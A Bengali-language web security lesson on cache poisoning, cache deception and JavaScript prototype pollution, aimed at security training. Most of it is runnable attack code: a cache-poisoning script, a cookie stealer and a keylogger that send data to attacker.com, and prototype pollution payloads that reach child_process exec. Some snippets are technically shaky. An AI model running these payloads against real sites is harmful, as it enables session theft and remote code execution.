# ক্লাস ১৯: Web Cache Poisoning & Prototype Pollution — CDN Attack, JS Object Pollution 🕸️

> **লেভেল:** Advanced | **সময়:** ৭ ঘণ্টা | **পূর্বশর্ত:** HTTP caching, JavaScript, web security

---

## 🎯 এই ক্লাসে যা শিখব

- Web cache কীভাবে কাজ করে
- Cache key এবং unkeyed inputs
- Web Cache Poisoning attack chain
- Cache deception attack
- Prototype Pollution — JavaScript object inheritance abuse
- Client-side prototype pollution → XSS
- Server-side prototype pollution → RCE
- DOM clobbering
- Real-world PortSwigger lab examples

---

## 🗄️ Web Cache Poisoning

```
HOW WEB CACHING WORKS:
━━━━━━━━━━━━━━━━━━━━━

Client → [CDN/Cache] → Origin Server

Cache Key (what the cache uses to identify requests):
• URL: https://target.com/home
• Host header
• Possibly query params

Unkeyed inputs (NOT part of cache key, but affect response):
• X-Forwarded-Host
• X-Forwarded-For
• X-Original-URL
• X-Rewrite-URL
• Accept-Language (sometimes)
• Custom headers

ATTACK IDEA:
1. Find unkeyed header that reflects in response
2. Inject XSS payload via that header
3. Get response cached
4. Every user who visits that URL gets the poisoned response!
```

---

## 🔍 Finding Cache Poisoning Vulnerabilities

```bash
# ═══════════════════════════════════════════════
# STEP 1: Detect caching
# ═══════════════════════════════════════════════

# Look for cache headers in response:
curl -I https://target.com/
# X-Cache: HIT        → cached response served
# X-Cache: MISS       → fetched from origin
# Age: 30             → cached for 30 seconds
# Cache-Control: public → cached
# Cf-Cache-Status: HIT  (Cloudflare)
# X-Varnish: ...        (Varnish)
# Via: 1.1 varnish     (Varnish)

# Cache buster: add random query param to bypass cache:
curl -I "https://target.com/?cb=$(date +%s)"

# ═══════════════════════════════════════════════
# STEP 2: Find headers reflected in response
# ═══════════════════════════════════════════════

# Test each header:
for header in "X-Forwarded-Host" "X-Host" "X-Forwarded-Server" "X-Original-URL" "X-Rewrite-URL"; do
    echo "Testing: $header"
    curl -s -H "$header: evil.attacker.com" \
        "https://target.com/?cb=$(date +%s)" | grep -i "evil\|attacker"
    echo "---"
done

# ═══════════════════════════════════════════════
# STEP 3: Verify the reflection is cached
# ═══════════════════════════════════════════════

# Send poisoned request (no cache buster):
curl -s -H "X-Forwarded-Host: attacker.com" https://target.com/

# Immediately check from clean client (incognito tab or curl):
curl -s https://target.com/ | grep "attacker.com"
# If found → CACHE POISONING CONFIRMED!
```

---

## 💉 Cache Poisoning Exploit

```python
# ═══════════════════════════════════════════════
# CACHE POISONING — XSS via unkeyed header
# ═══════════════════════════════════════════════

import requests
import time

TARGET = "https://target.com"
ATTACKER = "attacker.com"
YOUR_XSS_SERVER = "https://xss.attacker.com"

# Scenario: target.com includes absolute URLs from X-Forwarded-Host
# e.g.: <script src="https://[X-Forwarded-Host]/assets/app.js"></script>
# Poison this to: <script src="https://attacker.com/assets/app.js"></script>
# Serve malicious JS from attacker.com!

def poison_cache():
    # This is the poison request:
    r = requests.get(
        TARGET + "/",
        headers={
            "X-Forwarded-Host": ATTACKER,
            # Don't include cache buster — we WANT this to be cached!
        }
    )
    print(f"[*] Poison request: {r.status_code}")
    print(f"    Cache status: {r.headers.get('X-Cache', 'unknown')}")

    # Check if our payload is in the response:
    if ATTACKER in r.text:
        print(f"[+] Reflected in response!")

def verify_poison():
    time.sleep(1)
    # Clean request (no malicious header):
    r = requests.get(TARGET + "/")
    print(f"\n[*] Verification request: {r.status_code}")
    print(f"    X-Cache: {r.headers.get('X-Cache', 'unknown')}")
    if ATTACKER in r.text:
        print(f"[!!!] CACHE POISONED! Attacker domain in response!")
        return True
    return False

# Poison and verify:
poison_cache()
if verify_poison():
    # Now anyone visiting target.com loads JS from attacker.com!
    print("\n[+] Attack successful! Serve malicious JS at:")
    print(f"    https://{ATTACKER}/assets/app.js")

# What to serve from attacker.com:
# → Cookie stealer:
malicious_js = """
document.location='https://attacker.com/steal?c='+document.cookie;
"""

# → Keylogger:
malicious_js_keylogger = """
document.addEventListener('keyup', function(e){
    fetch('https://attacker.com/log', {
        method:'POST', body: JSON.stringify({
            key: e.key, url: location.href
        })
    });
});
"""

# ═══════════════════════════════════════════════
# CACHE DECEPTION ATTACK
# ═══════════════════════════════════════════════
# Different from poisoning!
# Cache deception: trick cache into storing PRIVATE pages
# Send victim: https://target.com/profile/../../static/cache.css
# Cache thinks it's a static file → stores it
# Attacker fetches same URL → gets victim's profile!

deception_urls = [
    "/api/user/profile/.css",
    "/account/details/static.jpg",
    "/dashboard/data.js",
    "/user/profile;.png",  # semicolon trick
    "/user/profile%0A.cache",
]

for url in deception_urls:
    # Step 1: Send victim to this URL (social engineering / CSRF)
    # Step 2: Cache stores the private page
    # Step 3: Attacker fetches:
    r = requests.get(TARGET + url)
    if r.status_code == 200 and "email" in r.text:
        print(f"[!] Cache deception works: {url}")
        print(f"    Private data: {r.text[:200]}")
```

---

## 🧬 Prototype Pollution

```javascript
// ═══════════════════════════════════════════════
// PROTOTYPE POLLUTION — JavaScript Concept
// ═══════════════════════════════════════════════

// Every JavaScript object inherits from Object.prototype
// If you can pollute Object.prototype, ALL objects are affected!

// Normal:
let obj = {};
console.log(obj.admin); // undefined

// Prototype pollution:
Object.prototype.admin = true;
let obj2 = {};
console.log(obj2.admin); // TRUE! (inherited)

// Attack vector: vulnerable merge/clone functions
function merge(target, source) {
  for (let key in source) {
    // Vulnerable: doesn't check for __proto__!
    target[key] = source[key];
  }
  return target;
}

// Pollution via __proto__:
let userInput = JSON.parse('{"__proto__": {"admin": true}}');
let cfg = {};
merge(cfg, userInput);
let anyObj = {};
console.log(anyObj.admin); // TRUE! Prototype polluted!

// Also via:
// {"constructor": {"prototype": {"admin": true}}}
// {"__proto__": {"isAdmin": true}}

// ─────────────────────────────────────────────
// CLIENT-SIDE PROTOTYPE POLLUTION → XSS
// ─────────────────────────────────────────────
// Vulnerable code pattern:
function setOptions(options) {
  let defaults = {};
  let settings = merge(defaults, options); // merge() vulnerable!
  if (settings.template) {
    document.innerHTML = settings.template; // XSS!
  }
}

// Pollution via URL:
// https://target.com/?__proto__[template]=<img src=x onerror=alert(1)>
// https://target.com/#__proto__[template]=<script>alert(1)</script>

// DOM Clobbering attack:
// <form id="config"><input name="admin" value="true"></form>
// window.config.admin → reads from DOM, returns "true"!
```

```python
# ═══════════════════════════════════════════════
# SERVER-SIDE PROTOTYPE POLLUTION → RCE
# ═══════════════════════════════════════════════
# Node.js + vulnerable merge → pollute server-side Object.prototype
# If prototype pollution reaches child_process.exec:
# → Remote Code Execution!

import requests

TARGET = "https://api.target.com"
headers = {"Authorization": "Bearer USER_TOKEN",
           "Content-Type": "application/json"}

# Test payloads for prototype pollution:
pp_payloads = [
    # Via __proto__:
    {"__proto__": {"polluted": "yes"}},
    # Via constructor.prototype:
    {"constructor": {"prototype": {"polluted": "yes"}}},
    # Nested object pollution:
    {"settings": {"__proto__": {"admin": True}}},
]

for payload in pp_payloads:
    r = requests.post(f"{TARGET}/settings", json=payload, headers=headers)
    print(f"Payload: {list(payload.keys())} → {r.status_code}")

# Verify pollution via secondary request:
r = requests.get(f"{TARGET}/debug", headers=headers)
if "polluted" in r.text or '"admin":true' in r.text:
    print("[!!!] PROTOTYPE POLLUTION CONFIRMED!")

# RCE attempts (if pollution is confirmed):
rce_payloads = [
    {
        "__proto__": {
            "argv0": "bash",
            "shell": "bash",
            "NODE_OPTIONS": "--require /proc/self/fd/0"
        }
    },
    {
        "__proto__": {
            "execPath": "bash",
            "execArgv": ["--eval", "require('child_process').exec('id > /tmp/pwn')"]
        }
    },
]

for payload in rce_payloads:
    r = requests.post(f"{TARGET}/settings", json=payload, headers=headers)
    print(f"RCE attempt: {r.status_code}: {r.text[:100]}")
```

---

## 🔧 Tools for Cache & Prototype Attacks

```bash
# ═══════════════════════════════════════════════
# PARAM MINER — Burp Extension for cache key discovery
# ═══════════════════════════════════════════════
# Install: BApp Store → Param Miner
# Right-click a request → Guess everything
# Automatically finds unkeyed parameters!

# ═══════════════════════════════════════════════
# PROTOTYPE POLLUTION SCANNER
# ═══════════════════════════════════════════════
# npm install -g proto-pollution-scanner
# proto-pollution-scanner -u https://target.com

# ------- Manual DOM XSS via URL hash -----------
# Test each query/hash parameter:
# https://target.com/?__proto__[innerHTML]=<img+src=x+onerror=alert(1)>
# https://target.com/?constructor[prototype][innerHTML]=<img+src=x+onerror=alert(1)>

# Automation with DalFox + custom parameters:
dalFox url https://target.com/ \
    --custom-payload "__proto__[innerHTML]=<img src=x onerror=alert(1)>"

# ═══════════════════════════════════════════════
# DETECT PROTOTYPE POLLUTION IN CLIENT-SIDE JS
# ═══════════════════════════════════════════════
# Open browser console on target site:
# Paste:
(function() {
    let obj = {};
    let url = new URLSearchParams(location.search);
    url.forEach((v, k) => {
        if (k === '__proto__') {
            let key2 = v.split('=')[0];
            let val2 = v.split('=')[1];
            let test = {};
            eval(`test${k}["${key2}"] = "${val2}"`);
            if (test[key2] !== undefined) {
                console.log('[Polluted!]', key2, '=', test[key2]);
            }
        }
    });
})();
// Then visit: https://target.com/?__proto__[test]=polluted
```

---

## ✅ চেকলিস্ট

- [ ] Target-এ caching headers ও X-Cache detect করেছি
- [ ] Unkeyed header find করেছি যা response-এ reflect হয়
- [ ] Cache poisoning: poisoned request পাঠিয়ে second request-এ confirm করেছি
- [ ] Cache deception attack test করেছি (private page to .css URL)
- [ ] JavaScript prototype pollution বুঝেছি (**proto** দিয়ে)
- [ ] Client-side PP → XSS URL parameter test করেছি
- [ ] Burp Param Miner extension দিয়ে unkeyed param scan করেছি
- [ ] Server-side PP পরীক্ষা করেছি Node.js app-এ
